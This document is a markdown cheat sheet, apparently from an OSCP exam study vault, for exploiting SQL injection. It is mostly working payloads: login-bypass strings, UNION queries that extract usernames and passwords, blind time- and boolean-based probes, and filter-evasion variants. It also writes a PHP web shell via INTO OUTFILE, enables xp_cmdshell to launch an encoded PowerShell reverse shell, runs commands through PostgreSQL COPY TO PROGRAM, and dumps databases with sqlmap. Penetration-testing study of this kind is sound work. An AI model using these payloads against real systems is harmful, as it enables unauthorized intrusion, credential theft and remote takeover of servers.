---
title: 'SQL injection: initial access, data extraction, and shell access'
description: A practical SQL injection path from parameter discovery and validation
  through data extraction and shell access.
tags:
  - exploitation
  - web
  - sqli
  - rce
  - oscp
  - initial-access
---

# SQL injection: initial access, data extraction, and shell access

## When to use this

- Target has web application
- Parameters accept user input (URL, POST, cookies)
- SQL error messages visible or boolean-based responses

## Quick detection

Check these for injection:
- URL parameters: ?id=1, ?search=, ?name=
- POST form fields
- Cookies
- HTTP headers (User-Agent, Referer)

Test with: ' OR '1'='1

## Authentication bypass (login forms)

Try these in the username (and sometimes password) field to skip a password check:

```sql
' OR 1=1 -- -
' OR '1'='1' -- -
admin' -- -
admin') -- -
' OR 1=1 LIMIT 1 -- -
" OR ""="
```

## SQLi types & exploitation

### 1. Union-based SQLi (fastest)

Best when: You can see output directly

Basic command:

```sql
' UNION SELECT 1,2,3,4,5 -- -
' UNION SELECT NULL,NULL,NULL -- -
' UNION SELECT user(),database(),version(),4,5 -- -
```

Example: Extract from users table

```sql
' UNION SELECT id, username, password, email, 5 FROM users -- -
```

Database enumeration:

```sql
' UNION SELECT 1,table_name,3,4,5 FROM information_schema.tables WHERE table_schema=database() -- -
' UNION SELECT 1,column_name,3,4,5 FROM information_schema.columns WHERE table_name='users' -- -
```

### 2. Time-based blind SQLi (no output)

Best when: No error messages, must infer data

Manual check:

```sql
' AND SLEEP(5) -- -
' OR SLEEP(5) -- -
```

If page delays 5 seconds = vulnerable

Extract single character:

```sql
' AND IF(SUBSTRING(user(),1,1)='r',SLEEP(5),0) -- -
```

### 3. Boolean-based blind SQLi (true/false)

Best when: Page responds differently for true/false

Test queries:

```sql
' AND '1'='1  (True response)
' AND '1'='2  (False response)
' AND LENGTH(user())>1  (True if username longer than 1 char)
' AND SUBSTRING(user(),1,1)='r'  (Test first character)
```

## Reaching RCE

### MySQL into file_priv (into OUTFILE)

Check for FILE privilege:

```sql
' UNION SELECT 1,2,3,FILE_PRIV,5 FROM mysql.user -- -
```

Write shell to web directory:

```sql
' UNION SELECT 1,2,'<?php system($_GET["cmd"]); ?>',4,5 INTO OUTFILE '/var/www/html/shell.php' -- -
```

Then access: http://target/shell.php?cmd=id

### Database stored procedures (SQL Server / MySQL 5.7.22+)

Microsoft SQL Server — enable `xp_cmdshell` first if it is disabled, then run commands:

```sql
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; --
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; --
'; EXEC xp_cmdshell 'whoami'; --
'; EXEC xp_cmdshell 'powershell -e <BASE64_REVERSE_SHELL>'; --
'; EXEC sp_OACreate "WScript.Shell",@shell OUT; EXEC sp_OAMethod @shell,"Run",Null,"cmd.exe /c whoami"; --
```

PostgreSQL command execution:

```sql
'; COPY (SELECT '') TO PROGRAM 'id'; --
'; DROP TABLE IF EXISTS c; CREATE TABLE c(o text); COPY c FROM PROGRAM 'id'; --
```

## Related notes

The current migrated root writeups do not document a complete SQL injection chain. Use these links to compare adjacent input and source-review techniques without treating them as SQLi proof:

- [[OSCP/03-Initial-Access/Web/02-Web-Discovery-and-Access-Control|Web discovery and access control]] — map inputs and establish the smallest reproducible request.
- [[Writeups/HTB-Machines/MonitorsFour-Writeup|MonitorsFour]] — authenticated command injection in Cacti; different sink, same input-to-execution reasoning.
- [[Writeups/HTB-Machines/Code|Code]] — older source-review notes; verify the evidence before extracting a SQL lesson.

## Tools

```bash
# Manual testing (recommended - shows why it works)
sqlmap -u "http://target/page?id=1" --dbs

# Faster full enumeration
sqlmap -u "http://target/page?id=1" --all-dbs --batch
```

## Common bypass filters

If basic payload blocked:

```sql
' /*!union*/ SELECT 1,2,3 -- -          (MySQL comments)
' UNiON SELECT 1,2,3 -- -               (Case variation)
' UNION/**/SELECT 1,2,3 -- -            (Comment bypass)
' AND 1=1 UNION SELECT NULL,NULL,NULL  (No quotes)
```

## Checklist during exam

- [ ] Test obvious parameters with single quote
- [ ] Check for SQL errors in output
- [ ] Try UNION SELECT with increasing column numbers
- [ ] If no output, try time-based blind SQLi
- [ ] Extract database version and user
- [ ] Find tables containing credentials
- [ ] Either dump creds or write shell file
- [ ] Get reverse shell or command execution

## Next step after SQLi access

Once you have command execution or credentials:
- Get a shell with the [[OSCP/Reference/Shells|shell reference]].
- Escalate with [[OSCP/04-Linux-Escalation/04-Linux-Privilege-Escalation|Linux privilege escalation]] or [[OSCP/05-Windows-Escalation/05-Windows-Privilege-Escalation|Windows privilege escalation]].
